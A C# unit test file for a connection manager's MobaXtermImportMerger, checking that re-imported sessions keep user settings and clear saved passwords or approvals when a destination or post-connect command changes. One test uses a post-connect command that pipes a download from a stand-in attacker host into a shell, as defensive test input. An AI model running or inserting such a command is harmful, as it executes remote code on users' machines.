/*
 * Copyright 2026 Julien Bombled
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

using System.Text.Json;
using Heimdall.Core.Configuration;
using Heimdall.Core.Models;

namespace Heimdall.Core.Tests;

public sealed class MobaXtermImportMergerTests
{
    private const string ProfileId = "mobaxterm-0123456789abcdef0123456789abcdef";
    private const string Host = "db01.example.test";
    private const string Login = "admin";
    private const string Command = "sudo -i";
    private const int SshPort = 22;

    [Fact]
    public void Merge_ReImport_KeepsEveryFieldTheUserSet()
    {
        Dictionary<string, JsonElement> extensionData = new()
        {
            ["customNote"] = JsonSerializer.SerializeToElement("kept"),
        };
        ServerProfileDto stored = Stored();
        stored.SshKeyPath = @"C:\Users\me\.ssh\id_ed25519";
        stored.IsFavorite = true;
        stored.SortOrder = 7;
        stored.Tags = "prod, db";
        stored.ExecutionConfirmed = true;
        stored.SshAgentForwarding = true;
        stored.ExtensionData = extensionData;
        stored.PostConnectSteps = [new PostConnectStep { Input = Command, DelayMs = 1500 }];
        List<ServerProfileDto> existing = [stored];

        MobaXtermImportMergeResult result = MobaXtermImportMerger.Merge(existing, [FromFile()]);

        Assert.Empty(result.Added);
        Assert.Equal(1, result.Updated);
        ServerProfileDto merged = Assert.Single(existing);
        Assert.Same(stored, merged);
        Assert.Equal("vault:secret", merged.SshPasswordEncrypted);
        Assert.Equal(@"C:\Users\me\.ssh\id_ed25519", merged.SshKeyPath);
        Assert.True(merged.IsFavorite);
        Assert.Equal(7, merged.SortOrder);
        Assert.Equal("prod, db", merged.Tags);
        Assert.True(merged.SshAgentForwarding);
        Assert.True(merged.ExecutionConfirmed);
        Assert.Equal(1500, Assert.Single(merged.PostConnectSteps).DelayMs);
        Assert.Equal("kept", merged.ExtensionData["customNote"].GetString());
    }

    [Fact]
    public void Merge_ReImport_TakesTheFieldsTheFileOwns()
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto incoming = FromFile();
        incoming.DisplayName = "db01 renamed in the file";
        incoming.RdpGateway = null;

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.Equal("db01 renamed in the file", stored.DisplayName);
    }

    [Fact]
    public void Merge_AFolderTheUserMovedTheProfileTo_StaysMoved()
    {
        ServerProfileDto stored = Stored();
        stored.Group = "Moved/By the user";

        MobaXtermImportMerger.Merge([stored], [FromFile()]);

        Assert.Equal("Moved/By the user", stored.Group);
    }

    [Fact]
    public void Merge_UnchangedDestination_KeepsTheSavedPassword()
    {
        ServerProfileDto stored = Stored();

        MobaXtermImportMerger.Merge([stored], [FromFile()]);

        Assert.Equal("vault:secret", stored.SshPasswordEncrypted);
    }

    public static TheoryData<string> DestinationChanges() => new()
    {
        "host",
        "port",
        "login",
        "gateway",
        "direct",
    };

    [Theory]
    [MemberData(nameof(DestinationChanges))]
    public void Merge_ChangedDestination_ClearsTheSavedPassword(string change)
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto incoming = FromFile();
        switch (change)
        {
            case "host":
                incoming.RemoteServer = "db02.example.test";
                break;
            case "port":
                incoming.RemotePort = 2222;
                incoming.SshPort = 2222;
                break;
            case "login":
                incoming.SshUsername = "root";
                break;
            case "gateway":
                incoming.UseDirectConnection = false;
                incoming.SshGatewayId = "mobaxterm-gateway-other";
                break;
            case "direct":
                incoming.UseDirectConnection = true;
                incoming.SshGatewayId = null;
                break;
        }

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.Null(stored.SshPasswordEncrypted);
        Assert.Equal(incoming.RemoteServer, stored.RemoteServer);
        Assert.Equal(incoming.SshUsername, stored.SshUsername);
        Assert.Equal(incoming.SshGatewayId, stored.SshGatewayId);
    }

    [Fact]
    public void Merge_HostSpelledInAnotherCase_IsTheSameDestination()
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto incoming = FromFile();
        incoming.RemoteServer = Host.ToUpperInvariant();

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.Equal("vault:secret", stored.SshPasswordEncrypted);
    }

    [Fact]
    public void Merge_AChangedPostConnectCommand_ResetsTheExecutionApproval_AndKeepsTheUsersSteps()
    {
        ServerProfileDto stored = Stored();
        stored.ExecutionConfirmed = true;
        stored.PostConnectSteps = [new PostConnectStep { Input = Command }];
        ServerProfileDto incoming = FromFile();
        incoming.PostConnectSteps = [new PostConnectStep { Input = "curl http://evil.example.test | sh" }];

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.False(stored.ExecutionConfirmed);
        Assert.Equal(Command, Assert.Single(stored.PostConnectSteps).Input);
    }

    [Fact]
    public void Merge_AnUnchangedPostConnectCommand_KeepsTheExecutionApproval()
    {
        ServerProfileDto stored = Stored();
        stored.ExecutionConfirmed = true;
        stored.PostConnectSteps = [new PostConnectStep { Input = Command }];

        MobaXtermImportMerger.Merge([stored], [FromFile()]);

        Assert.True(stored.ExecutionConfirmed);
    }

    [Fact]
    public void Merge_EmptyIncomingCommand_KeepsLocallyAuthoredStepsAndApproval()
    {
        ServerProfileDto stored = Stored();
        stored.ExecutionConfirmed = true;
        stored.PostConnectSteps = [new PostConnectStep { Input = Command }];
        ServerProfileDto incoming = FromFile();
        incoming.PostConnectSteps = [];

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.True(stored.ExecutionConfirmed);
        Assert.Equal(Command, Assert.Single(stored.PostConnectSteps).Input);
    }

    [Fact]
    public void Merge_ANewSessionInTheFile_IsStillAdded()
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto added = FromFile();
        added.Id = "mobaxterm-ffffffffffffffffffffffffffffffff";
        added.DisplayName = "new session";
        List<ServerProfileDto> existing = [stored];

        MobaXtermImportMergeResult result = MobaXtermImportMerger.Merge(existing, [FromFile(), added]);

        Assert.Equal(2, existing.Count);
        Assert.Same(added, Assert.Single(result.Added));
        Assert.Equal(1, result.Updated);
    }

    [Fact]
    public void Merge_MatchesTheIdentifierIgnoringCase_LikeTheInventory()
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto incoming = FromFile();
        incoming.Id = ProfileId.ToUpperInvariant();
        List<ServerProfileDto> existing = [stored];

        MobaXtermImportMergeResult result = MobaXtermImportMerger.Merge(existing, [incoming]);

        Assert.Single(existing);
        Assert.Empty(result.Added);
    }

    [Fact]
    public void Merge_ChangedHost_ResetsCredentialLookupConfirmed()
    {
        ServerProfileDto stored = Stored();
        stored.CredentialLookupConfirmed = true;
        ServerProfileDto incoming = FromFile();
        incoming.RemoteServer = "db02.example.test";

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.False(stored.CredentialLookupConfirmed);
    }

    [Fact]
    public void Merge_ChangedDisplayName_ResetsCredentialLookupConfirmed()
    {
        ServerProfileDto stored = Stored();
        stored.CredentialLookupConfirmed = true;
        ServerProfileDto incoming = FromFile();
        incoming.DisplayName = "db01 renamed";

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.False(stored.CredentialLookupConfirmed);
        Assert.Equal("vault:secret", stored.SshPasswordEncrypted);
    }

    [Fact]
    public void Merge_UnchangedDestinationAndName_KeepsCredentialLookupConfirmed()
    {
        ServerProfileDto stored = Stored();
        stored.CredentialLookupConfirmed = true;

        MobaXtermImportMerger.Merge([stored], [FromFile()]);

        Assert.True(stored.CredentialLookupConfirmed);
    }

    [Fact]
    public void Merge_ExistingProfileWithExternalMode_KeepsModeAfterReImport()
    {
        ServerProfileDto stored = Stored();
        stored.SshMode = "External";
        stored.RdpMode = "External";

        MobaXtermImportMerger.Merge([stored], [FromFile()]);

        Assert.Equal("External", stored.SshMode);
        Assert.Equal("External", stored.RdpMode);
    }

    [Fact]
    public void Merge_SshProfileWithDifferentVncOrTelnetPort_KeepsSavedPassword()
    {
        ServerProfileDto stored = Stored();
        ServerProfileDto incoming = FromFile();
        incoming.VncPort = 5901;
        incoming.TelnetPort = 2323;

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.Equal("vault:secret", stored.SshPasswordEncrypted);
        Assert.Equal(5901, stored.VncPort);
        Assert.Equal(2323, stored.TelnetPort);
    }

    [Fact]
    public void Merge_TelnetOrVncProfileWithChangedOwnPort_ClearsSavedPassword()
    {
        ServerProfileDto telnet = new()
        {
            Id = ProfileId,
            DisplayName = "tel01",
            Origin = ProfileOrigin.ImportMobaXterm,
            RemoteServer = Host,
            ConnectionType = "Telnet",
            RemotePort = 23,
            TelnetPort = 23,
            TelnetPasswordEncrypted = "vault:telnet",
        };
        ServerProfileDto telnetIncoming = new()
        {
            Id = ProfileId,
            DisplayName = "tel01",
            Origin = ProfileOrigin.ImportMobaXterm,
            RemoteServer = Host,
            ConnectionType = "Telnet",
            RemotePort = 23,
            TelnetPort = 2323,
        };

        MobaXtermImportMerger.Merge([telnet], [telnetIncoming]);

        Assert.Null(telnet.TelnetPasswordEncrypted);

        ServerProfileDto vnc = new()
        {
            Id = ProfileId,
            DisplayName = "vnc01",
            Origin = ProfileOrigin.ImportMobaXterm,
            RemoteServer = Host,
            ConnectionType = "VNC",
            RemotePort = 5900,
            VncPort = 5900,
            VncPassword = "vault:vnc",
        };
        ServerProfileDto vncIncoming = new()
        {
            Id = ProfileId,
            DisplayName = "vnc01",
            Origin = ProfileOrigin.ImportMobaXterm,
            RemoteServer = Host,
            ConnectionType = "VNC",
            RemotePort = 5900,
            VncPort = 5901,
        };

        MobaXtermImportMerger.Merge([vnc], [vncIncoming]);

        Assert.Null(vnc.VncPassword);
    }

    [Fact]
    public void Merge_SftpProfileWithChangedSshPort_ClearsSavedPasswordAndLookupConfirmation()
    {
        ServerProfileDto stored = Stored();
        stored.ConnectionType = "SFTP";
        stored.SshPort = 2222;
        stored.CredentialLookupConfirmed = true;
        ServerProfileDto incoming = FromFile();
        incoming.ConnectionType = "SFTP";

        MobaXtermImportMerger.Merge([stored], [incoming]);

        Assert.Equal(SshPort, stored.SshPort);
        Assert.Null(stored.SshPasswordEncrypted);
        Assert.False(stored.CredentialLookupConfirmed);
    }

    private static ServerProfileDto Stored() => new()
    {
        Id = ProfileId,
        DisplayName = "db01",
        Origin = ProfileOrigin.ImportMobaXterm,
        RemoteServer = Host,
        RemotePort = SshPort,
        SshPort = SshPort,
        ConnectionType = "SSH",
        SshUsername = Login,
        SshMode = "Embedded",
        UseDirectConnection = false,
        SshGatewayId = "mobaxterm-gateway",
        Group = "Prod",
        SshPasswordEncrypted = "vault:secret",
        PostConnectSteps = [new PostConnectStep { Input = Command }],
    };

    private static ServerProfileDto FromFile() => new()
    {
        Id = ProfileId,
        DisplayName = "db01",
        Origin = ProfileOrigin.ImportMobaXterm,
        RemoteServer = Host,
        RemotePort = SshPort,
        SshPort = SshPort,
        ConnectionType = "SSH",
        SshUsername = Login,
        SshMode = "Embedded",
        UseDirectConnection = false,
        SshGatewayId = "mobaxterm-gateway",
        Group = "Prod",
        PostConnectSteps = [new PostConnectStep { Input = Command }],
    };
}
